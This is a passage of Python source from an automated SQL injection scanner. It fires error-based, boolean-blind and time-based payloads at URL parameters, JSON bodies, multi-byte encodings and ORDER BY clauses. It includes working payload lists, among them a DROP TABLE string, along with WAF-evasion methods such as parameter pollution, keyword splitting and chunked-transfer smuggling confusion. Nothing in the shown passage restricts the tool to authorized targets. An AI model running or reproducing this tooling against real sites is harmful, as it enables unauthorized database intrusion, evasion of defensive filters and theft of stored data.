            payloads = self.STACKED_PAYLOADS[dbms]
            for payload_tpl in payloads:
                payload = payload_tpl.replace("{delay}", str(delay))
                test_params = params.copy()
                original = test_params[param_name][0] if isinstance(test_params[param_name], list) else test_params[param_name]
                test_params[param_name] = [str(original) + payload]
                test_url = self._build_url(base, test_params)
                
                body, elapsed = await self._fetch(test_url, session)
                if elapsed < 0:
                    continue
                
                # Time-based confirmation for WAITFOR/pg_sleep payloads
                if "{delay}" in payload_tpl and elapsed >= delay * 0.8:
                    # Verify with no-delay variant
                    verify_payload = payload_tpl.replace("{delay}", "0")
                    verify_params = params.copy()
                    verify_params[param_name] = [str(original) + verify_payload]
                    verify_url = self._build_url(base, verify_params)
                    _, verify_elapsed = await self._fetch(verify_url, session)
                    
                    if verify_elapsed >= 0 and verify_elapsed < delay * 0.5:
                        result = SQLiResult(
                            url=url,
                            parameter=param_name,
                            vulnerable=True,
                            injection_type="stacked",
                            dbms=dbms,
                            technique="Stacked queries (batched statements)",
                            payload_used=payload,
                            confidence=0.85,
                        )
                        logger.info(f"Stacked query SQLi found: {url} param={param_name} dbms={dbms}")
                        return result
                
                # Error-based confirmation for non-delay payloads
                elif body and self._detect_dbms(body):
                    result = SQLiResult(
                        url=url,
                        parameter=param_name,
                        vulnerable=True,
                        injection_type="stacked",
                        dbms=dbms,
                        technique="Stacked queries (error disclosure)",
                        payload_used=payload,
                        confidence=0.75,
                    )
                    logger.info(f"Stacked query (error) SQLi found: {url} param={param_name}")
                    return result
        
        return None

    async def test_json_body_injection(self, url: str, session: aiohttp.ClientSession,
                                        waf_name: Optional[str] = None) -> List[SQLiResult]:
        """Test JSON body parameter injection.
        
        v7.0 Step 5: Enhanced multi-technique JSON injection engine:
        1. Error-based — detect DBMS errors in response (with paren prefix variants)
        2. Boolean-blind — compare true/false condition response diffs
        3. Time-based — measure response delay with SLEEP/WAITFOR/pg_sleep/DBMS_PIPE
        4. Nested object mutation — inject into {"user":{"id":"PAYLOAD"}}
        5. Array injection — inject into {"ids":["1","PAYLOAD"]}
        6. Schema from URL params — auto-derive JSON keys from query string
        7. PUT/PATCH methods — test REST endpoints beyond just POST
        """
        import json as json_module
        results = []
        
        headers = {
            "User-Agent": self.user_agent,
            "Content-Type": "application/json",
            "Accept": "application/json",
        }
        
        # ---- Step 1: Build probe bodies from URL params + hardcoded guesses ----
        probe_bodies = []
        
        # v7.0: Auto-derive JSON keys from URL query parameters
        try:
            from urllib.parse import urlparse as _up, parse_qs as _pq
            _parsed = _up(url)
            _qs = _pq(_parsed.query)
            if _qs:
                url_derived = {k: (v[0] if v else "1") for k, v in _qs.items()}
                probe_bodies.append(url_derived)
        except Exception as _exc:
            logger.debug(f"Suppressed Exception: {_exc}")
            pass
        
        # Standard guesses
        probe_bodies.extend([
            {"username": "test", "password": "test"},
            {"email": "test@test.com", "password": "test"},
            {"id": "1", "action": "view"},
            {"search": "test", "page": "1"},
            {"user": "test", "pass": "test"},
            {"login": "test", "passwd": "test"},
            {"q": "test"},
            {"query": "test"},
        ])
        
        # ---- Step 1b: Determine HTTP methods to test ----
        # v7.0: REST APIs often use PUT/PATCH — test alongside POST
        http_methods = ["POST"]
        url_lower = url.lower()
        if any(seg in url_lower for seg in ("/api/", "/rest/", "/v1/", "/v2/", "/v3/", "/graphql")):
            http_methods.extend(["PUT", "PATCH"])
        
        # Try to get a baseline response with a clean body
        baseline_body = None
        baseline_resp = None
        baseline_status = None
        baseline_len = 0
        baseline_method = "POST"
        
        for method in http_methods:
            for json_body in probe_bodies:
                try:
                    async with self.semaphore:
                        req_func = getattr(session, method.lower())
                        async with req_func(
                            url, json=json_body, headers=headers,
                            allow_redirects=True, ssl=False, proxy=self.proxy
                        ) as resp:
                            baseline_resp = await resp.text(errors="ignore")
                            baseline_status = resp.status
                            baseline_len = len(baseline_resp)
                            if resp.status < 500:
                                baseline_body = json_body
                                baseline_method = method
                                break
                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    continue
            if baseline_body:
                break
        
        if baseline_body is None:
            baseline_body = probe_bodies[0] if probe_bodies else {"id": "1"}
        
        # ── v9.3: Baseline DBMS check — filter pre-existing error patterns ──
        # Also fetch the original page via GET to catch DBMS keywords in page content
        # (e.g. blog posts about SQL Server on blogspot.com)
        baseline_dbms = self._detect_dbms(baseline_resp) if baseline_resp else None
        if not baseline_dbms:
            try:
                _get_body, _ = await self._fetch(url, session)
                baseline_dbms = self._detect_dbms(_get_body) if _get_body else None
            except Exception:
                pass
        
        # ---- Step 2: Generate injection targets (flat + nested + array) ----
        injection_targets = []
        
        # Flat keys
        for key in baseline_body:
            injection_targets.append(("flat", key, None))
        
        # Nested objects: wrap each value in a sub-object
        for key in baseline_body:
            injection_targets.append(("nested", key, "id"))
            injection_targets.append(("nested", key, "value"))
        
        # Array injection
        for key in baseline_body:
            injection_targets.append(("array", key, 0))
        
        # ---- Step 3: Payload definitions ----
        
        # v7.0: Error-based payloads with paren prefix variants
        error_payloads = [
            # Standard string closers
            "'",
            "' OR '1'='1",
            "1 OR 1=1",
            "1' AND '1'='1",
            "1' UNION SELECT NULL-- -",
            "1'); DROP TABLE test-- -",
            # v7.0: Paren prefix variants (Step 2 parity)
            "') OR ('1'='1",
            "')) OR (('1'='1",
            '") OR ("1"="1',
            "') UNION SELECT NULL-- -",
            "')) UNION SELECT NULL,NULL-- -",
            # MSSQL-specific
            "'; WAITFOR DELAY '0:0:0'-- -",
            # PostgreSQL-specific
            "'; SELECT pg_sleep(0)-- -",
            # Numeric with parens
            ") OR 1=1-- -",
            ")) OR 1=1-- -",
        ]
        
        # v7.0: Expanded boolean-blind payload pairs (true_payload, false_payload)
        bool_pairs = [
            ("' OR '1'='1' -- -", "' OR '1'='2' -- -"),
            ("1 OR 1=1", "1 OR 1=2"),
            ("' OR 1=1-- -", "' OR 1=2-- -"),
            ("1' AND 1=1-- -", "1' AND 1=2-- -"),
            # v7.0: Paren prefix variants
            ("') OR ('1'='1", "') OR ('1'='2"),
            ("')) OR 1=1-- -", "')) OR 1=2-- -"),
            ('") OR ("1"="1', '") OR ("1"="2'),
            # Numeric
            (") OR 1=1-- -", ") OR 1=2-- -"),
        ]
        
        # v7.0: Expanded time-based payloads (payload, expected_delay, dbms)
        time_payloads = [
            ("' AND SLEEP(3)-- -", 3, "mysql"),
            ("1; WAITFOR DELAY '0:0:3'-- -", 3, "mssql"),
            ("' AND (SELECT * FROM (SELECT(SLEEP(3)))a)-- -", 3, "mysql"),
            ("1' AND pg_sleep(3)-- -", 3, "postgresql"),
            # v7.0: Paren prefix variants
            ("') AND SLEEP(3)-- -", 3, "mysql"),
            ("')) AND SLEEP(3)-- -", 3, "mysql"),
            ("') AND (SELECT pg_sleep(3))-- -", 3, "postgresql"),
            # Oracle: DBMS_PIPE.RECEIVE_MESSAGE blocks for N seconds
            ("' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',3)-- -", 3, "oracle"),
            # SQLite: heavy computation as timing side-channel
            ("' AND 1=randomblob(200000000)-- -", 2, "sqlite"),
            # MSSQL stacked
            ("'; WAITFOR DELAY '0:0:3'-- -", 3, "mssql"),
        ]
        
        def _build_injected_body(target_type, key, sub_key, payload, base_body):
            """Build the JSON body with injection payload."""
            body = base_body.copy()
            if target_type == "flat":
                body[key] = str(base_body.get(key, "1")) + payload
            elif target_type == "nested":
                body[key] = {sub_key: str(base_body.get(key, "1")) + payload}
            elif target_type == "array":
                body[key] = [str(base_body.get(key, "1")) + payload]
            return body
        
        async def _send_json(body, method=None):
            """Send a JSON request and return (status, text, elapsed)."""
            import time as time_mod
            _method = (method or baseline_method).lower()
            try:
                async with self.semaphore:
                    t0 = time_mod.monotonic()
                    req_func = getattr(session, _method)
                    async with req_func(
                        url, json=body, headers=headers,
                        allow_redirects=True, ssl=False, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=15)
                    ) as resp:
                        text = await resp.text(errors="ignore")
                        elapsed = time_mod.monotonic() - t0
                        return resp.status, text, elapsed
            except asyncio.TimeoutError:
                return 0, "", -1.0  # Sentinel: timeout, not a real 15s delay
            except Exception:
                return -1, "", -1.0
        
        def _detect_prefix(payload: str) -> str:
            """v7.0: Detect prefix from JSON payload for result storage."""
            stripped = payload.lstrip()
            # Check paren prefixes first
            import re as _re
            m = _re.match(r"""^(['"]?\)*)\s""", stripped)
            if m and ')' in (m.group(1) or ''):
                return m.group(1)
            if stripped.startswith("'"):
                return "'"
            elif stripped.startswith('"'):
                return '"'
            return "'"
        
        for target_type, key, sub_key in injection_targets:
            if results:
                break  # One confirmed finding per URL is enough
            
            target_label = f"JSON:{key}" if target_type == "flat" else f"JSON:{key}.{sub_key}" if target_type == "nested" else f"JSON:{key}[]"
            
            # --- Technique 1: Error-based ---
            for payload in error_payloads:
                if waf_name:
                    bypasses = self._apply_waf_bypass(payload, waf_name)
                    payload = bypasses[0]
                
                body = _build_injected_body(target_type, key, sub_key, payload, baseline_body)
                status, text, elapsed = await _send_json(body)
                
                if status <= 0:
                    continue
                
                dbms = self._detect_dbms(text)
                if dbms:
                    # v9.3: Skip if same DBMS error was already in baseline (false positive)
                    if baseline_dbms == dbms:
                        logger.debug(f"JSON body skip: {url} target={target_label} — "
                                     f"DBMS error '{dbms}' already in baseline response")
                        continue
                    results.append(SQLiResult(
                        url=url, parameter=target_label, vulnerable=True,
                        injection_type="error", dbms=dbms,
                        technique=f"JSON {target_type} body injection",
                        payload_used=f'{key}={payload}',
                        confidence=0.85, injection_point="post",
                        prefix=_detect_prefix(payload),
                    ))
                    logger.info(f"JSON error-based SQLi! {url} target={target_label} dbms={dbms}")
                    break
            
            if results:
                break
            
            # --- Technique 2: Boolean-blind ---
            for true_payload, false_payload in bool_pairs:
                if waf_name:
                    true_payload = self._apply_waf_bypass(true_payload, waf_name)[0]
                    false_payload = self._apply_waf_bypass(false_payload, waf_name)[0]
                
                true_body = _build_injected_body(target_type, key, sub_key, true_payload, baseline_body)
                false_body = _build_injected_body(target_type, key, sub_key, false_payload, baseline_body)
                
                _, true_text, _ = await _send_json(true_body)
                _, false_text, _ = await _send_json(false_body)
                
                if not true_text or not false_text:
                    continue
                
                # Compare: true and false conditions should produce different responses
                true_len = len(true_text)
                false_len = len(false_text)
                
                # Response length difference > 10% suggests boolean-blind
                if true_len > 0 and false_len > 0:
                    ratio = abs(true_len - false_len) / max(true_len, false_len)
                    
                    if ratio > 0.10 and true_text != false_text:
                        # Verify with a second pair to reduce false positives
                        verify_true = _build_injected_body(target_type, key, sub_key, "' OR 'a'='a' -- -", baseline_body)
                        verify_false = _build_injected_body(target_type, key, sub_key, "' OR 'a'='b' -- -", baseline_body)
                        _, vt_text, _ = await _send_json(verify_true)
                        _, vf_text, _ = await _send_json(verify_false)
                        
                        if vt_text and vf_text and vt_text != vf_text:
                            # Determine which DBMS by checking error patterns in either response
                            dbms = self._detect_dbms(true_text) or self._detect_dbms(false_text) or "unknown"
                            results.append(SQLiResult(
                                url=url, parameter=target_label, vulnerable=True,
                                injection_type="boolean",
                                dbms=dbms,
                                technique=f"JSON {target_type} boolean-blind",
                                payload_used=f'{key}: true={true_payload} false={false_payload} (diff={ratio:.0%})',
                                confidence=0.78, injection_point="post",
                                prefix=_detect_prefix(true_payload),
                            ))
                            logger.info(f"JSON boolean-blind SQLi! {url} target={target_label} diff={ratio:.0%}")
                            break
            
            if results:
                break
            
            # --- Technique 3: Time-based ---
            for payload, expected_delay, payload_dbms in time_payloads:
                if waf_name:
                    payload = self._apply_waf_bypass(payload, waf_name)[0]
                
                body = _build_injected_body(target_type, key, sub_key, payload, baseline_body)
                _, _, elapsed = await _send_json(body)
                
                if elapsed < 0:
                    continue  # Timeout/error sentinel — not a real delay
                if elapsed >= (expected_delay * 0.7):
                    # Verify: send again to confirm it's not just a slow endpoint
                    clean_body = baseline_body.copy()
                    _, _, clean_elapsed = await _send_json(clean_body)
                    
                    if elapsed > clean_elapsed * 2 and elapsed >= (expected_delay * 0.6):
                        results.append(SQLiResult(
                            url=url, parameter=target_label, vulnerable=True,
                            injection_type="time",
                            dbms=payload_dbms,
                            technique=f"JSON {target_type} time-based blind",
                            payload_used=f'{key}={payload} (delay={elapsed:.1f}s)',
                            confidence=0.72, injection_point="post",
                            prefix=_detect_prefix(payload),
                        ))
                        logger.info(f"JSON time-based SQLi! {url} target={target_label} delay={elapsed:.1f}s dbms={payload_dbms}")
                        break
        
        return results

    # ══════════════════════════ MULTI-BYTE (GBK) INJECTION ══════════════════════════

    async def test_multibyte_injection(self, url: str, session: aiohttp.ClientSession,
                                        waf_name: Optional[str] = None) -> List[SQLiResult]:
        """v7.0 B.7: Test multi-byte (GBK/Shift-JIS/Big5) encoding injection.

        When MySQL uses SET NAMES gbk / SET CHARACTER SET gbk, the
        addslashes() escape (\\') can be defeated by prepending a lead
        byte that forms a valid 2-byte GBK character with the backslash,
        leaving the quote unescaped.

        Tests each URL parameter with GBK/Shift-JIS/EUC-KR/Big5 lead-byte
        payloads and optional charset-manipulation headers.
        """
        results = []
        base, params = self._parse_url(url)
        if not params:
            return results

        # Multi-byte payloads: (encoded_payload, display_name, charset_hint)
        MB_PAYLOADS = [
            ("%bf%27 OR 1=1-- -", "GBK %bf%27", "gbk"),
            ("%A8%27 OR 1=1-- -", "GBK %A8%27", "gbk"),
            ("%bf%5c%27 OR 1=1-- -", "GBK explicit %bf%5c%27", "gbk"),
            ("%81%27 OR 1=1-- -", "Shift-JIS %81%27", "shift_jis"),
            ("%A1%27 OR 1=1-- -", "EUC-KR %A1%27", "euc-kr"),
            ("%A4%27 OR 1=1-- -", "Big5 %A4%27", "big5"),
            # Error-based extraction variants
            ("%bf%27 AND EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))-- -", "GBK EXTRACTVALUE", "gbk"),
            ("%bf%27 UNION SELECT NULL-- -", "GBK UNION", "gbk"),
        ]

        # Baseline (detect pre-existing errors)
        baseline_body, _ = await self._fetch(url, session)
        baseline_dbms = self._detect_dbms(baseline_body) if baseline_body else None

        ordered_params = self._prioritize_params(params)

        for param_name in ordered_params:
            for mb_payload, mb_name, charset in MB_PAYLOADS:
                test_params = params.copy()
                original = test_params[param_name][0] if isinstance(test_params[param_name], list) else test_params[param_name]
                test_params[param_name] = [str(original) + mb_payload]
                test_url = self._build_url(base, test_params)

                # Try with charset header to coerce server-side charset handling
                for extra_headers in [
                    {},  # No extra header — rely on URL-encoded bytes
                    {"Content-Type": f"text/html; charset={charset}"},
                    {"Accept-Charset": charset},
                ]:
                    try:
                        headers = {"User-Agent": self.user_agent}
                        headers.update(extra_headers)
                        async with self.semaphore:
                            async with session.get(
                                test_url, headers=headers,
                                allow_redirects=True, ssl=False, proxy=self.proxy,
                                timeout=aiohttp.ClientTimeout(total=self.timeout),
                            ) as resp:
                                body = await resp.text(errors="ignore")

                        dbms = self._detect_dbms(body)
                        if dbms and dbms != baseline_dbms:
                            extracted = self._extract_error_data(body)
                            result = SQLiResult(
                                url=url,
                                parameter=param_name,
                                vulnerable=True,
                                injection_type="error",
                                dbms=dbms,
                                technique=f"Multi-byte encoding bypass ({mb_name})",
                                payload_used=mb_payload,
                                confidence=0.85,
                                injection_point="url",
                                waf_evasion=waf_name or "",
                            )
                            if extracted.get("extracted"):
                                result.db_version = extracted["extracted"]
                            logger.info(
                                f"Multi-byte SQLi! {url} param={param_name} "
                                f"technique={mb_name} dbms={dbms}"
                            )
                            results.append(result)
                            return results  # One finding is enough
                    except Exception as e:
                        logger.debug(f"Multi-byte injection error ({mb_name}): {e}")
                        continue

        return results

    # ══════════════════════════ HPP-ENHANCED SCAN ══════════════════════════

    async def test_hpp_injection(self, url: str, session: aiohttp.ClientSession,
                                  waf_name: Optional[str] = None) -> List[SQLiResult]:
        """v7.0 B.3: HTTP Parameter Pollution as primary evasion vector.

        Instead of only running HPP as a last-resort step, this method applies
        HPP splitting strategies across ALL parameters during the normal scan flow.

        HPP strategies:
        1. Duplicate param: ?id=1&id=' OR 1=1-- - (backend concatenates or picks last)
        2. Split keyword: ?id=' UNI&id=ON SELECT ... (WAF sees fragments, backend joins)
        3. Array notation: ?id[]=1&id[]=' OR 1=1-- - (PHP array bypass)
        4. Comma-separated: ?id=1,' OR 1=1-- - (some backends split on comma)
        """
        results = []
        base, params = self._parse_url(url)
        if not params:
            return results

        # Baseline
        baseline_body, _ = await self._fetch(url, session)
        baseline_dbms = self._detect_dbms(baseline_body) if baseline_body else None

        ordered_params = self._prioritize_params(params)

        # HPP payload templates: list of (display_name, url_builder_func)
        # Each builder returns a full URL with the HPP manipulation applied
        hpp_payloads = [
            "' OR '1'='1",
            "' UNION SELECT NULL-- -",
            "' AND EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))-- -",
            "1 OR 1=1-- -",
        ]

        for param_name in ordered_params:
            original = params[param_name][0] if isinstance(params[param_name], list) else params[param_name]

            for payload in hpp_payloads:
                # Apply WAF bypass to the payload if WAF detected
                test_payload = payload
                if waf_name:
                    test_payload = self._apply_waf_bypass(payload, waf_name)[0]

                # Strategy 1: Duplicate param (backend picks last / concatenates)
                dup_query = urlencode(
                    {k: (v[0] if isinstance(v, list) else v) for k, v in params.items() if k != param_name}
                )
                dup_query += f"&{param_name}={original}&{param_name}={test_payload}"
                hpp_url_dup = f"{base}?{dup_query}" if dup_query else base

                # Strategy 2: Split SQL keyword across duplicate params
                split_query = urlencode(
                    {k: (v[0] if isinstance(v, list) else v) for k, v in params.items() if k != param_name}
                )
                if "UNION" in test_payload.upper():
                    # Split "UNION SELECT" across two params
                    parts = re.split(r'(?i)(UNION\s+(?:ALL\s+)?SELECT)', test_payload, maxsplit=1)
                    if len(parts) >= 3:
                        split_query += f"&{param_name}={original}{parts[0]}UNION&{param_name}= SELECT{parts[2]}"
                    else:
                        split_query += f"&{param_name}={original}{test_payload}"
                else:
                    split_query += f"&{param_name}={original}{test_payload}"
                hpp_url_split = f"{base}?{split_query}" if split_query else base

                # Strategy 3: Array notation (PHP picks last element)
                arr_query = urlencode(
                    {k: (v[0] if isinstance(v, list) else v) for k, v in params.items() if k != param_name}
                )
                arr_query += f"&{param_name}[]={original}&{param_name}[]={test_payload}"
                hpp_url_arr = f"{base}?{arr_query}" if arr_query else base

                for hpp_url, strategy_name in [
                    (hpp_url_dup, "duplicate_param"),
                    (hpp_url_split, "keyword_split"),
                    (hpp_url_arr, "array_notation"),
                ]:
                    try:
                        body, _ = await self._fetch(hpp_url, session)
                        if not body:
                            continue
                        dbms = self._detect_dbms(body)
                        if dbms and dbms != baseline_dbms:
                            extracted = self._extract_error_data(body)
                            result = SQLiResult(
                                url=url,
                                parameter=param_name,
                                vulnerable=True,
                                injection_type="error",
                                dbms=dbms,
                                technique=f"HPP bypass ({strategy_name})",
                                payload_used=f"HPP:{strategy_name} {payload}",
                                confidence=0.80,
                                injection_point="url",
                                waf_evasion=waf_name or "",
                            )
                            if extracted.get("extracted"):
                                result.db_version = extracted["extracted"]
                            logger.info(
                                f"HPP SQLi! {url} param={param_name} "
                                f"strategy={strategy_name} dbms={dbms}"
                            )
                            results.append(result)
                            return results  # One HPP finding is enough
                    except Exception as e:
                        logger.debug(f"HPP injection error ({strategy_name}): {e}")
                        continue

        return results

    # ══════════════════════════ CHUNKED TRANSFER INJECTION ══════════════════════════

    async def test_chunked_transfer_injection(self, url: str,
                                               session: aiohttp.ClientSession,
                                               waf_name: Optional[str] = None) -> List[SQLiResult]:
        """v7.0 B.6: Enhanced chunked transfer encoding WAF bypass.

        Many WAFs don't reassemble chunked HTTP bodies before inspection, or
        only inspect the first N bytes. This method sends SQLi payloads via
        chunked POST with multiple strategies:

        1. Variable chunk sizes (tiny 1-3 byte chunks to evade pattern matching)
        2. Mixed Content-Length + Transfer-Encoding (HTTP smuggling confusion)
        3. Chunk extensions (;ext=val after chunk size — ignored by servers, confuses WAFs)
        4. Zero-length chunk padding (0-length chunks interspersed for confusion)
        """
        results = []
        base, params = self._parse_url(url)
        if not params:
            return results

        ordered_params = self._prioritize_params(params)

        # Payloads to attempt via chunked encoding
        chunked_payloads = [
            ("' OR 1=1-- -", "basic_or"),
            ("' UNION SELECT NULL-- -", "union_null"),
            ("' AND EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))-- -", "extractvalue"),
            ("' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -", "floor_rand"),
        ]

        def _build_chunked_body(body_data: str, strategy: str) -> bytes:
            """Build raw chunked-encoded body using different strategies."""
            if strategy == "tiny_chunks":
                # 1-3 byte chunks — WAF can't pattern-match across chunk boundaries
                result_bytes = b""
                i = 0
                while i < len(body_data):
                    chunk_sz = random.randint(1, 3)
                    chunk = body_data[i:i + chunk_sz]
                    result_bytes += f"{len(chunk):x}\r\n{chunk}\r\n".encode()
                    i += chunk_sz
                result_bytes += b"0\r\n\r\n"
                return result_bytes
            elif strategy == "chunk_extensions":
                # Chunk extensions: 5;ext=randomval\r\ndata\r\n — confuses WAF parsers
                result_bytes = b""
                chunk_size = max(5, len(body_data) // 3)
                for i in range(0, len(body_data), chunk_size):
                    chunk = body_data[i:i + chunk_size]
                    ext = f";{random.choice(['a', 'ext', 'ver', 'x'])}={random.randint(1, 999)}"
                    result_bytes += f"{len(chunk):x}{ext}\r\n{chunk}\r\n".encode()
                result_bytes += b"0\r\n\r\n"
                return result_bytes
            elif strategy == "zero_padding":
                # Zero-padded hex chunk sizes (e.g. "00000005" not "5") — valid per RFC 7230,
                # confuses WAF parsers that expect compact hex sizes
                result_bytes = b""
                chunk_size = max(4, len(body_data) // 4)
                for i in range(0, len(body_data), chunk_size):
                    chunk = body_data[i:i + chunk_size]
                    result_bytes += f"{len(chunk):08x}\r\n".encode() + chunk + b"\r\n"
                result_bytes += b"0\r\n\r\n"
                return result_bytes
            else:
                # Standard: even split into 4 chunks
                result_bytes = b""
                chunk_size = max(5, len(body_data) // 4)
                for i in range(0, len(body_data), chunk_size):
                    chunk = body_data[i:i + chunk_size]
                    result_bytes += f"{len(chunk):x}\r\n{chunk}\r\n".encode()
                result_bytes += b"0\r\n\r\n"
                return result_bytes

        parsed_url = urlparse(url)
        post_base = f"{parsed_url.scheme}://{parsed_url.netloc}{parsed_url.path}"

        for param_name in ordered_params[:3]:  # Top 3 params only (expensive technique)
            original = params[param_name][0] if isinstance(params[param_name], list) else params[param_name]

            for payload, payload_name in chunked_payloads:
                # Apply WAF bypass to payload content too
                if waf_name:
                    payload = self._apply_waf_bypass(payload, waf_name)[0]

                body_data = urlencode({param_name: str(original) + payload})

                for strategy in ["tiny_chunks", "chunk_extensions", "zero_padding", "standard"]:
                    try:
                        chunked_body = _build_chunked_body(body_data, strategy)

                        headers_list = [
                            # Strategy A: Standard chunked
                            {
                                "Content-Type": "application/x-www-form-urlencoded",
                                "Transfer-Encoding": "chunked",
                                "User-Agent": self.user_agent,
                            },
                            # Strategy B: Mixed Content-Length + Transfer-Encoding
                            # (HTTP smuggling confusion — some WAFs honor CL, backend honors TE)
                            {
                                "Content-Type": "application/x-www-form-urlencoded",
                                "Transfer-Encoding": "chunked",
                                "Content-Length": str(len(body_data)),
                                "User-Agent": self.user_agent,
                            },
                        ]

                        for hdrs in headers_list:
                            async with self.semaphore:
                                async with session.post(
                                    post_base, data=chunked_body, headers=hdrs,
                                    allow_redirects=True, ssl=False, proxy=self.proxy,
                                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                                ) as resp:
                                    body = await resp.text(errors="ignore")

                            dbms = self._detect_dbms(body)
                            if dbms:
                                extracted = self._extract_error_data(body)
                                result = SQLiResult(
                                    url=url,
                                    parameter=param_name,
                                    vulnerable=True,
                                    injection_type="error",
                                    dbms=dbms,
                                    technique=f"Chunked transfer bypass ({strategy})",
                                    payload_used=f"chunked:{strategy} {payload}",
                                    confidence=0.82,
                                    injection_point="post",
                                    waf_evasion=waf_name or "",
                                )
                                if extracted.get("extracted"):
                                    result.db_version = extracted["extracted"]
                                logger.info(
                                    f"Chunked transfer SQLi! {url} param={param_name} "
                                    f"strategy={strategy} dbms={dbms}"
                                )
                                results.append(result)
                                return results  # One finding is enough
                    except Exception as e:
                        logger.debug(f"Chunked transfer error ({strategy}): {e}")
                        continue

        return results

    async def test_order_by_injection(self, url: str, param_name: str,
                                       session: aiohttp.ClientSession) -> Optional[SQLiResult]:
        """Test ORDER BY / GROUP BY clause injection.

        Checks if the parameter controls sorting — if so, injects subqueries.
        """
        base, params = self._parse_url(url)
        
        # ORDER BY params are typically named sort, order, orderby, sortby, dir, column
        order_names = {"sort", "order", "orderby", "sortby", "order_by", "sort_by",
                       "dir", "direction", "column", "col", "field", "sortfield"}
        if param_name.lower() not in order_names:
            return None
        
        for payload in self.ORDER_BY_PAYLOADS:
            test_params = params.copy()
            original = test_params[param_name][0] if isinstance(test_params[param_name], list) else test_params[param_name]
            test_params[param_name] = [str(original) + payload]
            test_url = self._build_url(base, test_params)
            
            body, _ = await self._fetch(test_url, session)
            if not body:
                continue
            
            dbms = self._detect_dbms(body)
            if dbms:
                result = SQLiResult(
                    url=url,
                    parameter=param_name,
                    vulnerable=True,
                    injection_type="error",
                    dbms=dbms,
                    technique="ORDER BY clause injection",
                    payload_used=payload,
                    confidence=0.80,
                )
                logger.info(f"ORDER BY injection found: {url} param={param_name}")
                return result
        
        return None

    async def scan(self, url: str, session: aiohttp.ClientSession = None,
                   waf_name: Optional[str] = None, protection_info=None) -> List[SQLiResult]:
        """Full SQL injection scan of a URL.
        
        Tests all parameters with smart ordering, then cookie/header/POST injection.
        Uses WAF-specific bypass payloads when WAF is detected.
        Detects technology to prioritize DBMS-specific payloads.
        
        Args:
            url: Target URL with parameters
            session: Optional aiohttp session
            waf_name: Optional detected WAF name for bypass payloads
            protection_info: Optional ProtectionInfo from WAF detector
            
        Returns:
            List of SQLiResult for each finding
        """
        # ═══ v9.5c: Global per-URL scan timeout (5 min default) ═══
        _GLOBAL_SCAN_TIMEOUT = 300  # seconds — prevents single-URL stalls from blocking the pipeline
        try:
            return await asyncio.wait_for(
                self._scan_inner(url, session, waf_name, protection_info),
                timeout=_GLOBAL_SCAN_TIMEOUT,
            )
        except asyncio.TimeoutError:
            logger.warning(f"[SQLi] Global scan timeout ({_GLOBAL_SCAN_TIMEOUT}s) for {url[:80]} — returning partial results")
            return []

    async def _scan_inner(self, url: str, session: aiohttp.ClientSession = None,
                          waf_name: Optional[str] = None, protection_info=None) -> List[SQLiResult]:
        """Internal scan implementation — called by scan() with a global timeout wrapper."""
        results = []
        own_session = False
        
        try:
            # ═══ v9.0: Early bail-out for clearly static/non-injectable URLs ═══
            parsed_check = urlparse(url)
            _path_lower = parsed_check.path.lower()
            _has_params = bool(parsed_check.query)
            
            # Static file extensions that NEVER have injection surfaces
            _static_page_exts = (
                '.html', '.htm', '.shtml', '.xhtml',
                '.txt', '.md', '.rst', '.csv', '.xml',
                '.pdf', '.doc', '.docx', '.ppt', '.pptx',
                '.jpg', '.jpeg', '.png', '.gif', '.svg', '.webp',
                '.mp3', '.mp4', '.avi', '.mov', '.zip', '.rar',
            )
            if not _has_params and any(_path_lower.endswith(ext) for ext in _static_page_exts):
                logger.debug(f"[SQLi] Skip static URL (no params + static ext): {url[:80]}")
                return results
            
            # URLs that are clearly content/article paths with no parameters
            _content_path_patterns = (
                '/blog/', '/article/', '/news/', '/post/', '/docs/',
                '/wiki/', '/guide/', '/tutorial/', '/forum/', '/topic/',
                '/archive/', '/epub/', '/cache/', '/video/', '/press/',
                '/about', '/contact', '/terms', '/privacy', '/faq/',
                '/testimonial', '/review/', '/lp/', '/comparison/',
                '/pricing/', '/pricing', '/pages/', '/howto/', '/help/',
                '/support/', '/careers/', '/jobs/', '/team/', '/staff/',
                '/partners/', '/features/', '/resources/', '/events/',
                '/webinar/', '/podcast/', '/newsletter/', '/subscribe/',
            )
            # Login/auth/register paths should NOT be skipped — they have POST forms
            _login_paths = ('/signup', '/register', '/login', '/auth/', '/oauth/')
            _is_login_path = any(pat in _path_lower for pat in _login_paths)
            if not _has_params and not _is_login_path and any(pat in _path_lower for pat in _content_path_patterns):
                logger.debug(f"[SQLi] Skip content path URL (no params): {url[:80]}")
                return results
            
            # Bare homepage with no params — nothing to inject
            if not _has_params and _path_lower in ('/', '', '/index.php', '/index.html', '/index.htm', '/default.aspx'):
                logger.debug(f"[SQLi] Skip bare homepage (no params): {url[:80]}")
                return results
            
            # Date-based blog URL pattern: /YYYY/MM/DD/ or /YYYY/MM/ (no params)
            if not _has_params and re.search(r'/20\d{2}/\d{2}/', _path_lower):
                logger.debug(f"[SQLi] Skip date-based blog URL (no params): {url[:80]}")
                return results

            if session is None:
                session = aiohttp.ClientSession(
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                    headers={"User-Agent": self.user_agent}
                )
                own_session = True
            
            # Detect technology from URL/headers for DBMS prioritization
            techs = self._detect_technology(url)
            likely_dbms = self._get_likely_dbms(techs)
            
            # Extract CMS from protection info
            if protection_info:
                if hasattr(protection_info, 'cms') and protection_info.cms:
                    cms_lower = protection_info.cms.lower()
                    if cms_lower in self.TECH_DBMS_MAP:
                        likely_dbms = self._get_likely_dbms([cms_lower])
                if hasattr(protection_info, 'waf') and protection_info.waf:
                    waf_name = protection_info.waf
            
            base, params = self._parse_url(url)
            
            # ═══ 1. URL Parameter Injection (smart-ordered) ═══
            if params:
                ordered_params = self._prioritize_params(params)
                if ordered_params:
                    logger.info(f"Testing {len(ordered_params)} params (ordered): {ordered_params}")
                else:
                    logger.debug(f"[SQLi] All params filtered as junk for {url[:80]}")
                
                # v3.6.6: Smart param scanning — prefer union/error (best for dumping)
